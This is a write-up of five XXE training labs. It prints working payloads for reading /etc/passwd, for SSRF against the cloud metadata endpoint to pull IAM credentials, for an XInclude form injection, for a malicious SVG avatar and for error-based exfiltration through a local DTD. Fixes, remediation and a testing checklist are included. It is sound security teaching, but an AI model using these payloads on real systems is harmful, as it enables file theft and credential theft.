# XXE — Five Labs, Five Channels

XML external entity injection is not an injection in the SQL sense. Nothing is concatenated, nothing is escaped badly. The application simply uses an XML parser with its **default** settings — and those defaults include features almost no application needs: external entity resolution, DTD loading, XInclude.

The parser then does exactly what the specification tells it to: read a file, fetch a URL, load a DTD. On behalf of a user who should never have been able to ask.

Five labs, solved in one session: two Apprentice, two Practitioner, one Expert.

---

## 1. The one question

> **What is the parser allowed to read, and who decided that?**

For SQL injection the question is *where does my data become code*. For XXE it is *where does my data become a file path or a URL*.

Two primitives do all the work:

```xml
<!ENTITY xxe SYSTEM "file:///etc/passwd">     <!-- read a file  -->
<!ENTITY xxe SYSTEM "http://169.254.169.254/"> <!-- fetch a URL -->
```

`SYSTEM` means "the value lives outside this document". That is a legitimate feature. It is also the vulnerability, because the application never intended for the value to come from *there*.

---

## 2. Lab — External entities to retrieve files (Apprentice)

### Observation

The "Check stock" button submits real XML:

```http
POST /product/stock HTTP/2
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>1</productId>
  <storeId>1</storeId>
</stockCheck>
```

Two facts decide everything:

1. The body is parsed as XML (`application/xml`).
2. `productId` is echoed back in the response (*"Invalid product ID: …"*), so whatever the entity resolves to will be printed.

### Payload

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

### Proof

```json
HTTP/2 400 Bad Request
"Invalid product ID: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
peter:x:12001:12001::/home/peter:/bin/bash
carlos:x:12002:12002::/home/carlos:/bin/bash"
```

**The status was `400`.** The file came back in full. Read the body, not the code — the fourth time this rule has paid off.

The file is also *recon*: it names real users (`peter`, `carlos`) with their home directories, which is the input to every later step.

### Root cause

The parser has `resolve_entities` / `load_external_dtd` enabled by default, and the application never disabled them.

### Fix

```python
# Python (lxml)
parser = etree.XMLParser(resolve_entities=False, no_network=True, load_dtd=False)

# Java
factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
factory.setFeature("http://xml.org/sax/features/external-general-entities", false);
factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```

Disable DTDs entirely if the format does not need them. Never rely on sanitising the *input* — the feature lives in the parser.

---

## 3. Lab — XXE to perform SSRF (Apprentice)

Same wire format, different scheme:

```xml
<!ENTITY xxe SYSTEM "http://169.254.169.254/">
```

### The walk

Each response named the next path:

| Payload path | Response |
|---|---|
| `http://169.254.169.254/` | `latest` |
| `/latest/meta-data/` | `iam` |
| `/latest/meta-data/iam/security-credentials/` | `admin` |
| `…/security-credentials/admin` | `{"Code":"Success","AccessKeyId":"ASIA…","SecretAccessKey":"…","Token":"…"}` |

### Proof

AWS credentials, including `Type: AWS-HMAC`, returned inside *"Invalid product ID"*.

### Why this matters more than file read

`file://` reads one machine. `http://` gives the application's entire network position: internal panels, service APIs, and the cloud metadata endpoint that hands out credentials. **XXE-to-SSRF is the escalation path that turns a file read into account takeover of the infrastructure.**

### Responsible handling

On a live target: capture the **minimum** proof (two lines), never use the keys, never touch the account, report immediately as critical.

---

## 4. Lab — XInclude (Practitioner)

### Observation

```http
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1
```

No XML in sight. The server builds the document itself:

```xml
<stockCheck><productId>1</productId></stockCheck>
```

So `<!DOCTYPE` cannot be introduced — anything I type lands *inside an element*, as text. The classic payload is dead before it starts.

### Payload

```xml
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

(URL-encoded into the form body.)

### Why each part is required

| Part | Why it fails without it |
|---|---|
| `xmlns:xi="…/XInclude"` | `xi:include` is an unknown element without the namespace |
| `xi:include` | the instruction itself |
| `parse="text"` | without it the parser tries to interpret `/etc/passwd` **as XML** and fails |
| `href="file:///…"` | the source |

### Proof

`/etc/passwd` returned inside *"Invalid product ID"*.

### Root cause

XInclude is enabled in the parser, and the application embeds user input into an XML document it parses. **You do not need control of the whole document — one text node is enough.**

---

## 5. Lab — XXE via image file upload (Practitioner)

### Observation

The blog comment form accepts an avatar. The default for every comment is `/resources/images/avatarDefault.svg`.

**SVG is XML.** And the server-processed upload means the file is parsed — visible in the result: our uploads were stored as `.png`, i.e. the server *converted* them, which requires reading them.

### Payload — `avatar.svg`

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="0" y="20" font-size="14">&xxe;</text>
</svg>
```

Uploaded as the comment avatar, the response stored:

```html
<img src="/post/comment/avatars?filename=3.png" class="avatar">
```

and opening that URL showed a 200×200 image containing the hostname text: `3e9de82312a`.

### Root cause

The upload feature looks like a file feature. The backend is an XML parser. **The file-type allowlist checks the extension; the parser checks nothing.**

### Fix

Disable DTD/external entities in whatever library rasterises SVG (librsvg, ImageMagick, Batik), or reject SVG for user avatars entirely. Rasterise in a sandbox with no filesystem access and no network.

---

## 6. Lab — Retrieving data by repurposing a local DTD (Expert)

### Why the previous four are all blocked

| Channel | Status here |
|---|---|
| entity echoed in response | ❌ response is just *"Invalid product ID"* |
| external URL | ❌ out-of-band blocked |
| file read echoed | ❌ nothing is echoed |

What remains: **error messages**.

### The two rules that make it possible

1. A parameter entity **cannot** be used inside another parameter entity's definition — *in an internal DTD*.
2. A **hybrid** DTD relaxes that rule, provided the entity being redefined is declared in the **external** DTD.

So: find an external DTD that already exists on the server, and redefine one of its entities.

### Step 1 — does the DTD exist?

```xml
<!DOCTYPE foo [ <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd"> %local_dtd; ]>
```

Response: `200 OK` body `245` — the normal stock answer. **No error, so the file exists and parsed.** (Missing file → `failed to load external entity …`.)

Parameter entities use `%name;` and are only referenced inside the DTD; general entities use `&name;` inside the document body. Mixing them up is the most common reason this lab appears "broken".

### Step 2 — redefine an entity declared by that DTD

`docbookx.dtd` declares `ISOamso`.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

### Proof

```json
"XML parser exited with error: java.io.FileNotFoundException:
 /nonexistent/root:x:0:0:root:/root:/bin/bash
 daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
 ...
 carlos:x:12002:12002::/home/carlos:/bin/bash"
```

The server tried to open a file whose *name* is the contents of `/etc/passwd`. The exception message carried the data out.

### How it actually works, line by line

| Line | Role |
|---|---|
| `%local_dtd` | loads the local DTD, which declares `ISOamso` |
| `%ISOamso '…'` | **redefines** it — allowed only because it was declared in the external DTD |
| `%file` | the contents of `/etc/passwd` |
| `%eval` | defines `%error` as an entity whose SYSTEM URL is `file:///nonexistent/<contents of %file>` |
| `%eval;` `%error;` | executes: the parser attempts to open that nonexistent path |
| `%local_dtd;` | instantiates the DTD, which executes the definitions above |

`&#x25;` is `%` and `&#x26;` is `&` — written as character references because the raw characters would break the surrounding declaration.

### Root cause

Same as always: external entity resolution is enabled. The Expert difficulty is not a stronger defence — it is a **blocked exfiltration channel**, defeated by using the error output as the channel.

---

## 7. The pattern

| Lab | What was intercepted | Channel used |
|---|---|---|
| 1 | `productId` in an XML body | entity echoed in response |
| 2 | same | `http://` instead of `file://` |
| 3 | one form value the server embeds | `xi:include` inside a text node |
| 4 | an uploaded avatar | SVG parsed server-side |
| 5 | same as 1, but silent | parse error message |

**One vulnerability, five doors.** The skill is not memorising payloads; it is knowing which channel is still open.

---

## 8. Findings table

| # | Lab | Class | Impact | Severity |
|---|---|---|---|---|
| 1 | File retrieval | XXE — external entity | arbitrary file read | High |
| 2 | SSRF via XXE | XXE → SSRF | internal network + cloud metadata credentials | Critical |
| 3 | XInclude | XXE — XInclude | arbitrary file read where no DOCTYPE is possible | High |
| 4 | SVG upload | XXE — parser in a file handler | arbitrary file read via a "file upload" | High |
| 5 | Local DTD (Expert) | Blind XXE — error-based | file read with out-of-band fully blocked | High |

---

## 9. Remediation

1. **Disable DOCTYPE declarations** outright in every XML parser. `disallow-doctype-decl` in Java; `resolve_entities=False`, `load_dtd=False`, `no_network=True` in lxml.
2. **Disable XInclude** where it is not explicitly needed.
3. **Inventory every XML parser**: SOAP, RSS, sitemaps, DOCX/XLSX/ODS, SVG rasterisers, SAML, Excel import, config parsers. The endpoint in the UI is rarely where the parser lives.
4. **Rasterise untrusted images in a sandbox** with no filesystem and no network, or refuse SVG.
5. **Never echo parser errors to the user.** Error messages are an exfiltration channel; return a generic failure and log details server-side.
6. **Do not sanitise input looking for `<!ENTITY`** — the feature is in the parser configuration, not in the payload.

---

## 10. Testing checklist

- [ ] Does any request carry XML (`application/xml`, `text/xml`)? Add a `DOCTYPE` and use `&xxe;` in every field.
- [ ] **Test one data node at a time** — only some are echoed.
- [ ] No visible XML? Try `Content-Type: text/xml` on a form endpoint — parsers often accept it.
- [ ] Control a single value that the server embeds? Try `xi:include`.
- [ ] File upload accepting images/documents? Try SVG, DOCX, XLSX.
- [ ] Nothing echoed? Switch to `http://` and watch for out-of-band hits.
- [ ] Out-of-band blocked? Try error-based: point at a nonexistent path and read the exception.
- [ ] Enumerate local DTDs, then repurpose one entity for the error-based technique.
- [ ] On cloud targets: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`.

---

## 11. Lessons

1. **The vulnerability is a default.** Every lab was solved by *using* a feature the spec defines and the application never needed. Configuration, not cleverness.
2. **XXE is not about the endpoint.** Two of five labs had no XML in the UI at all — a form field and an avatar. Look at the parser, not the request.
3. **`parse="text"` is what makes XInclude work** on non-XML files. Without it the parser tries to read `/etc/passwd` as XML and dies quietly.
4. **`SYSTEM` is the whole vulnerability in one word** — "the value comes from outside this document".
5. **A normal response can confirm a file exists.** In the Expert lab, `245` (no error) proved `docbookx.dtd` was present. Absence of an error is also a signal.
6. **When every channel is closed, the error message is the channel.** Exfiltration does not require a network connection.
7. **`400` and `200` never decided anything in these labs.** The contents of the body did, five times out of five.
8. **File read is recon.** `/etc/passwd` gives usernames and home directories; the metadata endpoint gives credentials. Neither is the end state.
9. **On live targets, touch nothing.** Keys and credentials are evidence, not tools — minimum capture, immediate report.

---

## 12. Bridge to real targets

The same question, applied to a hosting platform:

- **XML surfaces**: SOAP/REST endpoints accepting `application/xml`, import/export tools (WordPress, CSV→XML, sitemap ingestion), RSS/Atom fetching, SAML, SVG avatars, DOCX/XLSX uploads.
- **First move** is never a payload — it is finding out *which library* parses the XML and whether external entities are on.
- **Second move** is the file read (`file:///etc/passwd`), because it is local and side-effect free.
- **Third move** is SSRF, because that is where the severity lives.

Same discipline as every lab above: one data node, one variable, and read the response before writing the next request.
